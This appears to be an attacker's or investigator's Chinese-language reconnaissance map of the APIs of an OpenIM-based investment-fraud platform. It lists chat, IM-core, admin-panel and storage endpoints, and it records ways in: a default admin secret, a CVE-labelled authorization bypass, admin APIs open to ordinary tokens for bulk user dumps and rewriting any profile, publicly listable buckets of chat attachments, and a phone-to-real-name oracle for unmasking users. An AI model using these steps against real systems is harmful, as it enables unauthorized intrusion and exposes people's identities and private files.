# OpenIM / 聊天服务实测接口地图

实测于一套 OpenIM 系资金盘（会员 App + 自建 IM + pma OpenIM-Admin）。路径以实际返回为准，先小请求探活再放量。

## 1. 聊天服务（chat.<domain>/chat）——用 chatToken 或 imToken
| 路径 | 方法 | 参数 | 返回 |
|---|---|---|---|
| `/account/login` | POST | `{phoneNumber, areaCode, password, platform, autoLogin}` | `{imToken, chatToken, userID}` |
| `/account/code/send` | POST | `{phoneNumber, areaCode, usedFor:int}` | 短信码；usedFor 枚举随 fork 变化 |
| `/account/register` | POST | `{phoneNumber, areaCode, password, verifyCode, platform, autoLogin}` | 需真实短信码；`系统错误` = 码校验失败/通道异常 |
| `/user/search/full` | POST | `{keyword, pagination:{pageNumber, showNumber}}` | 用户列表，**phoneNumber 打码** `138****8000` |
| `/object/put` | POST | multipart + `operationID` 头 | 上传需 token |

- 头名：`token: <chatToken>`（不是 Authorization）；`operationID` 必带，缺失回 `header must have operationID`。
- 聊天登录用 `account` 字段 = AccountNotFound；必须 `phoneNumber`。

## 2. IM 核心（10001/10002）——用 imToken
头：`token`、`sendID`、`platformID`、`operationID`。
| 路径 | 说明 |
|---|---|
| `/auth/get_admin_token` | `{secret, userID}`；secret 默认 openIM123，生产常改 |
| `/user/get_users_info` | `{userIDs:[...]}`；返回无手机号 |
| `/user/get_users` | CVE-2026-69115 可越权；pagination 必填 |
| `/group/get_group_member_list` | 成员列表（仅 userID） |
| `/msg/search_msg` | `{userID, keyword, pagination}`；实测只回前 5–6 条、翻页为空，别指望全量 |

## 3. 管理 API（pma.<domain>/api）——imToken 可直接打（CVE）
头：`token: <imToken>`、`operationID`。
| 路径 | 说明 |
|---|---|
| `/api/user/get_users` | 全量 IM 用户（userID/昵称/faceURL/createTime/status） |
| `/api/user/get_all_users_uid` | 同上，仅 uid |
| `/api/group/get_groups` | 实测 2,663 群；100/页可翻 |
| `/api/user/update_user_info` | 写任意用户昵称/头像；`UserInfo` 嵌套对象 |
| `/api/conversation/get_conversations` | 需 `conversationIDs` |
| `/api/account/info` | 普通 imToken → 404；member token → TokenMalformed |
| `/api/account/login` | 需 `token` 头；不能用来首次登录 |

- 错误分级有用：`TokenMalformedError`（格式/密钥不符）、`TokenNotExistError`（签名对但不在服务端 store）、`signature is invalid`（不同服务的 JWT）、404（服务在但资源/账号不存在）。
- 面板 SPA：`/umi.<hash>.js`、localStorage `IMAdminToken` / `IMAdminUserID`。

## 4. 对象存储/文件服务
- 聊天对象 URL：`/api/object/<userID>/<原文件名>` → 302 到 S3 预签名（对象键是 md5）。
- 文件服务 GET 路由存在，但 `/object/list`、`/object/get`、`/object/stat` 对 POST 回 405、对 GET 回 SPA —— 没有可用的枚举接口。
- 对象桶常可公列：`?list-type=2&max-keys=1000`；`openim/data/hash/<md5>` 为聊天附件，`openim/temp/年/月/日/时/分/秒/*.presigned` 为原始上传。

## 5. 会员侧配合点
- `/api/user/check`：`{mobile}` 或 `{uid}` → `{realname}`（双向 oracle，手机号还原的核心）。
- `/api/index/login`：`{mobile, password}` → token（payload 含完整 mobile、userId）。
- `/api/index/forgetPassword`：要 `name+idCard+mobile`，缺一不可——不能只凭姓名+手机重置。
- `/api/index/register`：常有图形码为空、分享码可用的洞；注册即得可用账号。
